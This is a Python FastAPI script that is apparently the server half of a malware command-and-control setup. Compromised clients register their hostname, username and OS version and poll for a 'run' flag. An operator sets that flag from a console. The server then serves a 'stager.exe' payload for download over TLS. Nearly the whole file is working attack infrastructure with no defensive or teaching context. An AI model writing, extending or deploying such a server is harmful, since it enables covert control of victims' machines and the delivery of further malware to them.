import uvicorn
import uuid
import asyncio
from fastapi import FastAPI, Response
from pydantic import BaseModel
from contextlib import asynccontextmanager
import os

app = FastAPI()

# store clients
clients = {}

# Read stager.exe binary once
STAGER_EXE = None
STAGER_PATH = "stager.exe"  # Your compiled stager.exe

class SystemInfo(BaseModel):
    hostname: str
    username: str
    os_version: str


@app.post("/register")
async def register(info: SystemInfo):
    client_id = str(uuid.uuid4())
    data = info.model_dump()  
    clients[client_id] = {"info": data, "run": False}

    print("\n[NEW CLIENT]")
    print(f"ID: {client_id}")
    print(f"Info: {data}")

    return {"client_id": client_id}



@app.get("/poll/{client_id}")
async def poll(client_id: str):
    if client_id not in clients:
        return {"run": False}
    return {"run": clients[client_id]["run"]}

# NEW: Endpoint to download stager.exe
@app.get("/download/stager.exe")
async def download_stager():
    global STAGER_EXE
    
    # Load stager.exe if not already loaded
    if STAGER_EXE is None:
        if os.path.exists(STAGER_PATH):
            with open(STAGER_PATH, "rb") as f:
                STAGER_EXE = f.read()
        else:
            return Response(
                content=b"Stager not found",
                status_code=404
            )
    
    # Return binary with proper headers
    return Response(
        content=STAGER_EXE,
        media_type="application/octet-stream",
        headers={
            "Content-Disposition": "attachment; filename=stager.exe",
            "Content-Length": str(len(STAGER_EXE))
        }
    )



# -------------------------------------------------------------------
# Lifespan (modern replacement for deprecated @app.on_event)
# -------------------------------------------------------------------
shutdown_event = asyncio.Event()    # we'll use this to stop Uvicorn

@asynccontextmanager
async def lifespan(app: FastAPI):
    asyncio.create_task(cli_loop())
    yield
    # nothing required here, server will close after should_exit
    print("Lifespan cleanup done.")

app.router.lifespan_context = lifespan


# -------------------------------------------------------------------
# CLI LOOP
# -------------------------------------------------------------------
uvicorn_server = None  # will hold server instance


async def cli_loop():
    await asyncio.sleep(1)
    print("\nServer CLI ready. Type:")
    print("  list        -> show clients")
    print("  run <id>    -> set run flag")
    print("  quit        -> exit\n")

    loop = asyncio.get_event_loop()

    while True:
        cmd = await loop.run_in_executor(None, input, "> ")

        if cmd == "list":
            print("\nConnected clients:")
            for cid, data in clients.items():
                print(f"ID: {cid}  run={data['run']}  info={data['info']}")
            print("")

        elif cmd.startswith("run "):
            cid = cmd.split(" ", 1)[1]
            if cid in clients:
                clients[cid]["run"] = True
                print(f"Run flag enabled for {cid}")
            else:
                print("Client not found")

        elif cmd == "quit":
            print("Shutting down...")

            # signal Uvicorn to exit
            if uvicorn_server:
                uvicorn_server.should_exit = True

            return    # stop CLI loop


# -------------------------------------------------------------------
# MAIN: start Uvicorn programmatically to gain access to server object
# -------------------------------------------------------------------
if __name__ == "__main__":
    config = uvicorn.Config(
        app,
        host="0.0.0.0",
        port=8443,
        ssl_keyfile="key.pem",
        ssl_certfile="cert.pem",
        log_level="warning",
    )

    uvicorn_server = uvicorn.Server(config)

    # this call BLOCKS until should_exit = True
    asyncio.run(uvicorn_server.serve())
